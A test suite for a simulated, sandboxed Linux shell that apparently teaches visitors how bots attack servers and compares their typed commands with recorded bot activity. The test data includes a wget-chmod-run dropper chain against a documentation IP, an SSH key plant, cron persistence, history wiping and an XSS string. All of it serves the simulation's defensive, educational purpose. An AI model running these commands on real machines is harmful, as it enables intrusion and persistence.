import { describe, it, expect, vi, afterEach } from "vitest";
import fs from "node:fs";
import path from "node:path";
import { lex, wordText } from "../lib/shell/lex";
import { MAX_INPUT, createMachine, promptOf, run } from "../lib/shell/run";
import { resolvePath } from "../lib/shell/fs";
import { ATTACK, LOOK_AROUND, compileTechniques, inCommon, recap, suggest, techniquesIn } from "../lib/shell/guide";
import { compareShort, compareText, lookupCommand, mainProgram } from "../lib/shell/lookup";
import { explainStep } from "../lib/explain";

const NOW = Date.UTC(2026, 10, 3, 14, 5, 9);

/** Runs lines one after another and returns the last result, as one string. */
function type(...lines) {
  let state = createMachine("root", NOW);
  let result;
  for (const line of lines) {
    result = run(state, line, NOW);
    state = result.state;
  }
  return { ...result, text: result.output.map((o) => o.text).join(""), kinds: result.output.map((o) => o.kind) };
}
const out = (...lines) => type(...lines).text;

describe("lex", () => {
  const words = (line) => lex(line).tokens.map((t) => (t.type === "word" ? wordText(t) : `<${t.op}>`));

  it("splits words, quotes and operators", () => {
    expect(words(`echo 'a;b' "c d"&&ls>x`)).toEqual(["echo", "a;b", "c d", "<&&>", "ls", "<>>", "x"]);
  });

  it("keeps $(…) in one word, brackets inside it included", () => {
    expect(words("ls -lh $(echo (a) | cat) b")).toEqual(["ls", "-lh", "$(echo (a) | cat)", "b"]);
  });

  it("reads 2> as a descriptor and '2 >' as an argument", () => {
    expect(lex("ls 2>x").tokens[1]).toMatchObject({ op: ">", fd: 2 });
    expect(words("ls 2 > x")).toEqual(["ls", "2", "<>>", "x"]);
  });

  it("reports an open quote", () => {
    expect(lex("echo 'a").unterminated).toBe("'");
    expect(lex('echo "a').unterminated).toBe('"');
  });

  it("drops comments, but not a # inside a word", () => {
    expect(words("echo a#b # c")).toEqual(["echo", "a#b"]);
  });
});

describe("resolvePath", () => {
  it.each([
    ["..", "/var/log", "/var"],
    ["../../../..", "/var/log", "/"],
    ["~/.ssh", "/tmp", "/root/.ssh"],
    ["./a//b/.", "/tmp", "/tmp/a/b"],
    ["/bin/ls", "/", "/usr/bin/ls"],
  ])("%s from %s is %s", (p, cwd, expected) => {
    expect(resolvePath(p, cwd, "/root")).toBe(expected);
  });
});

describe("the simulated shell", () => {
  it("answers every command it suggests", () => {
    // A suggestion that answers "command not found" would be a poor joke.
    for (const command of [...LOOK_AROUND, ...ATTACK.map((a) => a.command)]) {
      const { output } = type("cd /tmp", "wget -q http://198.51.100.7/bins.sh", "chmod +x bins.sh", command);
      const errors = output.filter((o) => o.kind === "err" && !/no crontab for|^--2026/.test(o.text));
      expect(errors, command).toEqual([]);
    }
  });

  it("can explain every command it suggests", () => {
    for (const command of [...LOOK_AROUND, ...ATTACK.map((a) => a.command)]) {
      expect(explainStep(command), command).toBeTruthy();
    }
  });

  it("answers the way the commands do", () => {
    expect(out("uname -s -m")).toBe("Linux x86_64\n");
    expect(out("whoami")).toBe("root\n");
    expect(out("id")).toBe("uid=0(root) gid=0(root) groups=0(root)\n");
    expect(out("pwd")).toBe("/root\n");
    expect(out("cat /proc/cpuinfo | grep name | wc -l")).toBe("2\n");
    expect(out("free -m | grep Mem | awk '{print $2 ,$3, $4, $5, $6, $7}'")).toBe("1982 497 304 1 1181 1376\n");
    expect(out("cat /proc/uptime | cut -d. -f1")).toBe("3561120\n");
    expect(out("ls -lh $(which ls)")).toMatch(/^-rwxr-xr-x 1 root root .*\/usr\/bin\/ls\n$/);
    expect(out('echo -e "\\x6F\\x6B"')).toBe("ok\n");
    expect(out("echo $((225*302+96))")).toBe("68046\n");
    expect(out("/bin/./uname")).toBe("Linux\n");
  });

  it("answers an unknown command like bash", () => {
    const { text, kinds, state, programs } = type("frobnicate --now");
    expect(text).toBe("bash: frobnicate: command not found\n");
    expect(kinds).toEqual(["err"]);
    expect(state.status).toBe(127);
    expect(programs).toEqual([]);
  });

  it.each([
    ["ls /nope", "ls: cannot access '/nope': No such file or directory\n"],
    ["cd /nope", "bash: cd: /nope: No such file or directory\n"],
    ["cat /etc", "cat: /etc: Is a directory\n"],
    ["./nope", "bash: ./nope: No such file or directory\n"],
    ["chmod 777", "chmod: missing operand after ‘777’\nTry 'chmod --help' for more information.\n"],
    ["ls &&", "bash: syntax error: unexpected end of file\n"],
    ["; ls", "bash: syntax error near unexpected token `;'\n"],
    ["echo 'a", "bash: unexpected EOF while looking for matching `''\nbash: syntax error: unexpected end of file\n"],
    ["uname -a 2 > /dev/null", "uname: extra operand ‘2’\nTry 'uname --help' for more information.\n"],
    ["echo a > $NOPE", "bash: $NOPE: ambiguous redirect\n"],
    ["rm -rf /", "rm: it is dangerous to operate recursively on '/'\nrm: use --no-preserve-root to override this failsafe\n"],
  ])("%s fails the way it should", (line, expected) => {
    expect(out(line)).toBe(expected);
  });

  it("walks through a whole dropper", () => {
    const steps = ["cd /tmp", "wget http://198.51.100.7/bins.sh"];
    const fetched = type(...steps);
    expect(fetched.text).toContain("Saving to: ‘bins.sh’");
    expect(fetched.text).toContain("Simulated: no request was made.");
    expect(out(...steps, "./bins.sh")).toBe("bash: ./bins.sh: Permission denied\n");
    const ran = type(...steps, "chmod +x bins.sh", "./bins.sh");
    expect(ran.kinds).toEqual(["note"]);
    expect(ran.text).toMatch(/nothing was downloaded/);
    expect(out(...steps, "rm -rf bins.sh", "ls")).toBe("");
  });

  it("does the same on one line", () => {
    const { state, text } = type("cd /tmp || cd /run; wget -q http://198.51.100.7/a; chmod 777 a; sh a; ./a; rm -rf a; rm -rf a.1");
    expect(text.match(/Simulated: /g)).toHaveLength(3);
    expect(state.cwd).toBe("/tmp");
    expect(state.disk.has("/tmp/a")).toBe(false);
  });

  it("honours && and ||", () => {
    expect(out("false && echo a || echo b")).toBe("b\n");
    expect(out("cd /nope 2>/dev/null || cd /tmp && pwd")).toBe("/tmp\n");
  });

  it("writes, appends and reads files", () => {
    expect(out("echo one > /tmp/a; echo two >> /tmp/a; cat /tmp/a")).toBe("one\ntwo\n");
    expect(out("echo one > /tmp/a; > /tmp/a; cat /tmp/a")).toBe("");
    expect(out("cd ~ && rm -rf .ssh && mkdir .ssh && echo key >> .ssh/authorized_keys && cat ~/.ssh/authorized_keys")).toBe("key\n");
    expect(out("ls /nope 2>/dev/null")).toBe("");
    expect(out("ls /nope > /tmp/log 2>&1; cat /tmp/log")).toMatch(/cannot access/);
  });

  it("expands variables, but not inside single quotes", () => {
    expect(out(`X=val; echo $X "$X" '$X' \${X}y`)).toBe("val val $X valy\n");
    expect(out("X=1 true; echo [$X]")).toBe("[]\n");
    expect(out("false; echo $?")).toBe("1\n");
  });

  it("matches file names with *", () => {
    expect(out("cd /tmp; touch a.sh b.sh c; ls *.sh")).toBe("a.sh  b.sh\n");
    expect(out("cd /tmp; echo *")).toBe("*\n");
  });

  it("keeps what happens in $(…) in there", () => {
    expect(out("echo $(cd /tmp; pwd); pwd")).toBe("/tmp\n/root\n");
  });

  it("remembers history, and forgets it when told", () => {
    expect(out("id", "history")).toBe("    1  id\n    2  history\n");
    expect(out("id", "history -c", "history")).toBe("    1  history\n");
  });

  it("keeps a scheduled task", () => {
    expect(out("crontab -l")).toBe("no crontab for root\n");
    expect(out('echo "* * * * * /tmp/x" | crontab -; crontab -l')).toBe("* * * * * /tmp/x\n");
  });

  it("locks a file with chattr", () => {
    expect(out("cd /tmp; echo a > f; chattr +i f; rm -f f")).toBe("rm: cannot remove 'f': Operation not permitted\n");
    expect(out("cd /tmp; echo a > f; chattr +i f; chattr -ia f; rm -f f; ls")).toBe("");
  });

  it("holds a login that is not root to its own files", () => {
    let { state } = run(createMachine("ubuntu", NOW), "cd", NOW);
    const as = (line) => run(state, line, NOW).output.map((o) => o.text).join("");
    expect(promptOf(state)).toBe("ubuntu@server:~$");
    expect(as("cat /etc/shadow")).toBe("cat: /etc/shadow: Permission denied\n");
    expect(as("echo x > /etc/passwd")).toBe("bash: /etc/passwd: Permission denied\n");
    expect(as("ls /root")).toBe("ls: cannot open directory '/root': Permission denied\n");
    expect(as("echo x > a; cat a")).toBe("x\n");
  });

  it("shows where it is in the prompt", () => {
    expect(promptOf(createMachine("root", NOW))).toBe("root@server:~#");
    expect(promptOf(type("cd /tmp").state)).toBe("root@server:/tmp#");
    expect(promptOf(type("cd .ssh").state)).toBe("root@server:~/.ssh#");
  });

  it("ends on exit, but not on an exit inside a script", () => {
    expect(type("exit").exited).toBe(true);
    expect(type("id; exit; id").text.match(/uid/g)).toHaveLength(1);
    expect(type("sh -c 'exit'").exited).toBe(false);
  });

  it("clears the screen", () => {
    expect(type("id; clear; pwd")).toMatchObject({ cleared: true, text: "/root\n" });
  });

  it("runs a script the visitor wrote", () => {
    expect(out("echo 'id -u; pwd' > /tmp/x; sh /tmp/x")).toBe("0\n/root\n");
    expect(out("echo 'id -u' | sh")).toBe("0\n");
    expect(out("echo 'id -u' > /tmp/x; chmod +x /tmp/x; /tmp/x | wc -l")).toBe("1\n");
  });

  it("says what it does not do", () => {
    expect(type("for i in 1 2; do ls; done").kinds).toEqual(["note"]);
    expect(type("cat << EOF").kinds).toEqual(["note"]);
    expect(type("help").text).toMatch(/uname, id, whoami/);
  });

  it("does not change the state it was given", () => {
    const before = createMachine("root", NOW);
    const files = before.disk.size;
    run(before, "echo x > /tmp/a; cd /tmp; X=1; crontab -r", NOW);
    expect(before.disk.size).toBe(files);
    expect(before.cwd).toBe("/root");
    expect(before.env.has("X")).toBe(false);
    expect(before.history).toEqual([]);
  });

  describe("with input meant to break it", () => {
    it("cuts a long line", () => {
      const { state } = type(`echo ${"a".repeat(5000)}`);
      expect(state.history[0]).toHaveLength(MAX_INPUT);
    });

    it("stops a script that calls itself", () => {
      const { text } = type("echo '/tmp/x; /tmp/x; /tmp/x' > /tmp/x; chmod +x /tmp/x; /tmp/x");
      expect(text).toMatch(/Stopped/);
    });

    it("does not let a file or a variable grow without end", () => {
      const doubling = Array.from({ length: 30 }, () => "cat a a > b; cat b > a");
      const { state } = type("cd /tmp", "echo aaaaaaaaaaaaaaaaaaaaaaaa > a", ...doubling);
      expect(state.disk.get("/tmp/a").content.length).toBeLessThanOrEqual(4000);
      const grown = type("X=aaaaaaaaaaaaaaaa", ...Array.from({ length: 30 }, () => "X=$X$X"));
      expect(grown.state.env.get("X").length).toBeLessThanOrEqual(1000);
    });

    it("does not let the disk fill up with files", () => {
      const { state } = type(...Array.from({ length: 60 }, (_, i) => `mkdir -p /tmp/${Array.from({ length: 20 }, (__, j) => `${i}.${j}`).join("/")}`));
      expect(state.disk.size).toBeLessThanOrEqual(300);
    });

    it("caps what one line prints", () => {
      const { text } = type("cat /proc/cpuinfo > /tmp/a", `cat ${"/tmp/a ".repeat(30)}`);
      expect(text.length).toBeLessThan(6100);
      expect(text).toMatch(/output cut short/);
    });

    it("refuses a grep pattern that would hang the page", () => {
      const started = performance.now();
      type(`echo ${"a".repeat(200)} > /tmp/a`, "grep '(a+)+$' /tmp/a", "grep '(a|a)*b' /tmp/a", "grep '.*.*.*.*.*b' /tmp/a");
      expect(performance.now() - started).toBeLessThan(500);
    });

    it("treats names every object has as unknown commands", () => {
      for (const name of ["constructor", "__proto__", "toString", "hasOwnProperty"]) {
        expect(out(name)).toBe(`bash: ${name}: command not found\n`);
      }
      expect(out("echo [$constructor$__proto__]")).toBe("[]\n");
    });

    it("keeps markup as text", () => {
      expect(out("echo '<img src=x onerror=alert(1)>'")).toBe("<img src=x onerror=alert(1)>\n");
    });

    it("makes a usable account out of any username", () => {
      expect(createMachine("../../etc", NOW).home).toBe("/home/.._.._etc");
      expect(createMachine("", NOW).user).toBe("root");
      expect(createMachine("x".repeat(500), NOW).user).toHaveLength(32);
    });

    it("never throws, whatever is typed", () => {
      // A small deterministic fuzz over the pieces that have meaning here.
      const bits = ["ls", "cat", "echo", "$(", ")", "'", '"', "`", "|", "||", "&&", ";", ">", ">>", "<", "2>&1", "$X", "${", "}", "*", "?", "~", "/", "..", "/tmp/a", "-", "--", "-n", "\\", "=", "X=", "[", "]", "awk", "{print $1}", "grep", "cut", "head", "-c", "sh", "sudo", "busybox", "wget", "chmod", "(", "&", "\n", "é", "\u0000"];
      let seed = 7;
      const next = (n) => (seed = (seed * 48271) % 2147483647) % n;
      let state = createMachine("root", NOW);
      for (let i = 0; i < 4000; i++) {
        const line = Array.from({ length: 1 + next(9) }, () => bits[next(bits.length)]).join(next(3) ? " " : "");
        expect(() => (state = run(state, line, NOW).state), line).not.toThrow();
      }
    });
  });

  it("has nothing in it that could run or fetch anything", () => {
    const dir = path.resolve(__dirname, "../lib/shell");
    for (const name of ["lex.js", "fs.js", "programs.js", "run.js", "guide.js"]) {
      const code = fs.readFileSync(path.join(dir, name), "utf8").replace(/\/\*[\s\S]*?\*\/|\/\/.*$/gm, "");
      expect(code, name).not.toMatch(/\beval\b|new Function|\bfetch\(|XMLHttpRequest|innerHTML|\bimport\(|window\.|document\./);
    }
  });
});

describe("suggest", () => {
  const rows = [
    { command: "whoami", total: "12289" },
    { command: "uname -s -v -n -r -m", total: "358755" },
    { command: "id", total: "544" },
  ];

  it("puts what bots run most first, and uncounted ones last", () => {
    const { look } = suggest([], rows);
    expect(look.slice(0, 3).map((s) => s.command)).toEqual(["uname -s -v -n -r -m", "whoami", "id"]);
    expect(look[3].total).toBeNull();
  });

  it("does not suggest what has been run", () => {
    expect(suggest(["whoami"], rows).look.map((s) => s.command)).not.toContain("whoami");
  });

  it("follows the attack from wherever the visitor is", () => {
    expect(suggest([], rows).attack.command).toBe("cd /tmp");
    expect(suggest(["cd /tmp"], rows).attack.command).toMatch(/^wget/);
    expect(suggest(["curl -O http://198.51.100.7/x"], rows).attack.command).toMatch(/^chmod/);
    expect(suggest(ATTACK.map((a) => a.command), rows).attack.command).toBe("exit");
  });
});

describe("techniques", () => {
  const catalogue = [
    { id: "T1105", name: "Ingress Tool Transfer (T1105)", patterns: [{ source: "wget", flags: "i" }] },
    { id: "T1082", name: "System Info Discovery (T1082)", patterns: [{ source: "uname", flags: "i" }] },
    { id: "T0001", name: "Broken", patterns: [{ source: "(", flags: "" }] },
    { id: "T0002", name: "From an older API" },
  ];

  it("tags with the server's patterns and skips what it cannot use", () => {
    const compiled = compileTechniques(catalogue);
    expect(compiled.map((t) => t.id)).toEqual(["T1105", "T1082"]);
    expect(techniquesIn("uname -a; wget http://198.51.100.7/a", compiled)).toEqual(["T1105", "T1082"]);
    expect(techniquesIn("pwd", compiled)).toEqual([]);
  });
});

describe("recap", () => {
  it("lists each command once and counts the ones bots share", () => {
    const found = { exact: { total: 5, unique_ips: 2 }, template: null, program: null };
    const never = { exact: null, template: null, program: null };
    const r = recap([
      { line: "id", found, tags: [], meaning: null },
      { line: "id", found, tags: [], meaning: null },
      { line: "wget x", found: never, tags: ["T1105"], meaning: null },
      { line: "pwd", found: null, tags: [], meaning: null },
    ]);
    expect(r.steps.map((s) => [s.line, s.times])).toEqual([["id", 2], ["wget x", 1], ["pwd", 1]]);
    expect(r).toMatchObject({ shared: 1, lookedUp: 2, techniques: ["T1105"] });
  });

  it("finds what a real session also ran", () => {
    const events = [{ command: "ls" }, { command: null }, { command: "cd /tmp; /usr/bin/wget http://x.example/a && chmod +x a" }];
    expect(inCommon(["wget", "id", "chmod", "ls", "echo"], events)).toEqual(["wget", "chmod", "ls"]);
    expect(inCommon(["w"], events)).toEqual([]);
  });
});

describe("lookupCommand", () => {
  afterEach(() => { vi.restoreAllMocks(); });

  it("sends a hash and the program, never the command", async () => {
    const fetchMock = vi.fn((url) => Promise.resolve({ ok: true, json: () => Promise.resolve({ url }) }));
    global.fetch = fetchMock;
    await lookupCommand("/lookup", "  whoami ", ["whoami"]);
    expect(fetchMock.mock.calls[0][0]).toBe(
      `/lookup?sha256=${await hashOf("whoami")}&program=whoami`
    );
  });

  it("leaves out a program the shell did not know, so a slip stays private", async () => {
    const fetchMock = vi.fn(() => Promise.resolve({ ok: true, json: () => Promise.resolve({}) }));
    global.fetch = fetchMock;
    await lookupCommand("/lookup", "hunter2", []);
    expect(fetchMock.mock.calls[0][0]).not.toMatch(/hunter2|program/);
  });

  it("adds the address-free form when there is an address", async () => {
    const fetchMock = vi.fn(() => Promise.resolve({ ok: true, json: () => Promise.resolve({}) }));
    global.fetch = fetchMock;
    await lookupCommand("/lookup", "wget http://198.51.100.7/bins.sh", ["wget"]);
    expect(fetchMock.mock.calls[0][0]).toContain(`template=${await hashOf("wget http://<IP>/bins.sh")}`);
    expect(fetchMock.mock.calls[0][0]).not.toContain("198.51.100.7");
  });

  it("picks the program a line is about", () => {
    expect(mainProgram(["cd", "wget", "chmod"])).toBe("wget");
    expect(mainProgram(["cd"])).toBeNull();
  });

  it("puts the comparison in words", () => {
    const base = { exact: null, template: null, program: null };
    expect(compareText({ ...base, exact: { total: 1, unique_ips: 1 } })).toBe("Bots have run exactly this once, from 1 address.");
    expect(compareText({ ...base, exact: { total: 23331, unique_ips: 1055 } })).toBe("Bots have run exactly this 23,331 times, from 1,055 addresses.");
    expect(compareText({ ...base, template: { total: 41, commands: 9 } })).toBe("Bots have run this 41 times, with other addresses in it.");
    expect(compareText({ ...base, program: { name: "wget", total: 585 } })).toBe("No bot has run exactly this, but they have used wget at least 585 times.");
    expect(compareText({ ...base, program: { name: "last", total: 0 } })).toBe("No bot has run exactly this here.");
    expect(compareShort(null)).toBe("not looked up");
    expect(compareShort({ ...base, exact: { total: 7, unique_ips: 1 } })).toBe("7 times");
  });
});

async function hashOf(text) {
  const digest = await crypto.subtle.digest("SHA-256", new TextEncoder().encode(text));
  return [...new Uint8Array(digest)].map((b) => b.toString(16).padStart(2, "0")).join("");
}
